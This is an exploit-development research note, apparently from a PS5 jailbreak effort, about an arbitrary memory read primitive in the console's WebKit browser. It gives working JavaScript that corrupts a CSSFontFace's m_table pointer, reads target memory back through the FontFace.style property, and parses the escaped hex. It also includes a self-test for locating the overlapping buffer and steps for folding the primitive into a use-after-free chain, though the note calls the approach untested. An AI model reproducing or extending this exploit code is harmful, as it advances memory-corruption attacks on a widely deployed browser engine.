# Alternative CSS Read: fire_blob's .style Direct Read

**Date:** 2026-11-30
**Source:** F:\PS5-14.10-Research\.local\syscall_primitive\fire_blob.js
**Status:** Documented from code reading. NOT tested on galberik chain.

## The Problem

Our `pack_read_graph` + `target.display` mechanism returns CSS dimension values ("0s", "0px")
instead of quoted strings. The root cause is CSSValue ClassType byte 0x00 (Primitive) needing
to be 0x44 (String) on the PS5 WebKit build. The fix is untested.

## fire_blob's Alternative: FontFace.style Direct Read

fire_blob.js uses a completely different CSS read mechanism that bypasses pack_read_graph:

### How it works:

1. **BK = buffer overlapping a CSSFontFace struct** (found by self-test)
2. **Write target address**: `p64(BK, 0x38, target_addr)` — sets CSSFontFace.m_table to point at target
3. **Read**: `String(FC[ZI].style)` — browser evaluates the FontFace's style property
   - This dereferences m_table at +0x38 and formats the result as a CSS string
   - The bytes at target_addr come back as CSS escaped hex: `\XXXXXX `
4. **Parse**: `rdStyle()` function parses the hex escapes back into 8 bytes

### Key code (fire_blob.js):

```javascript
function rdStyle() {
  var raw = String(FC[ZI].style);  // FC = FontFace array, ZI = index
  if (!raw || raw === 'normal') return null;
  var out = [], pos = raw.charAt(0) === '"' ? 1 : 0;
  var end = raw.slice(-1) === '"' ? raw.length - 1 : raw.length;
  while (pos < end && out.length < 8) {
    if (raw.charAt(pos) === '\\') {
      pos++; var dg = '';
      while (pos < end && dg.length < 6 && /[0-9a-fA-F]/.test(raw.charAt(pos))) {
        dg += raw.charAt(pos); pos++;
      }
      if (dg) { if (raw.charAt(pos) === ' ') pos++; out.push(parseInt(dg, 16) & 0xFF); }
    } else { out.push(raw.charCodeAt(pos)); pos++; }
  }
  if (out.length < 8) return null;
  var r = 0n;
  for (var q = 7; q >= 0; q--) r = (r << 8n) | BigInt(out[q]);
  return r;
}

function rd1(addr) {
  p64(BK, 0x38, addr);  // write target addr to CSSFontFace.m_table
  return rdStyle();       // read via .style property
}
```

### Self-test to find BK:
```javascript
for (var bi = 0; bi < BUFS.length; bi++) {
  p64(BUFS[bi][0], 0x38, SELF + 0x38n);  // write known value
  var pv = rdStyle();                       // read back
  if (pv !== null && pv === SELF + 0x38n) { // verify round-trip
    BK = BUFS[bi][0];
    break;
  }
}
```

## Why This Might Bypass Our Blocker

Our `pack_read_graph` builds a chain of fake CSS value nodes (A→C→V→B) to encode
an arbitrary address as a CSS property. The ClassType byte issue means the CSS engine
interprets our fake nodes as Primitive values instead of String values.

fire_blob's approach is different: it doesn't build fake CSS value nodes at all.
Instead, it directly manipulates the CSSFontFace object's m_table pointer, which
the browser dereferences when evaluating the `.style` property getter. The returned
string is in CSS escape format (`\XXXXXX`), which is then parsed.

This bypasses the entire CSS value node chain and the ClassType issue.

## Integration with galberik (arw.js)

To use this in galberik:
1. After the carrier overlap and UAF, we have the winner_view (writable buffer overlapping CSSFontFace)
2. Write target address to `winner_view` at offset +0x38 (m_table)
3. Read `stage_face.style` or `target.style` (whichever is the UAF'd FontFace)
4. Parse the CSS escaped hex string with rdStyle()

**Key question:** Does galberik's UAF give us access to the CSSFontFace object's
`.style` property? The fire_blob uses `FC[ZI].style` where FC is a FontFace array.
In galberik, the overlapped CSSFontFace is accessed differently — need to check
if `.style` is accessible on the stage_face or target FontFace objects.

## Priority

This is worth trying on 14.00 if the CSS type fix (byte 7 = 0x44) doesn't work.
It's a simpler mechanism that avoids the ClassType issue entirely.

If galberik doesn't expose the FontFace's `.style` property in JS, we'd need to
find another way to trigger the m_table dereference from JS.
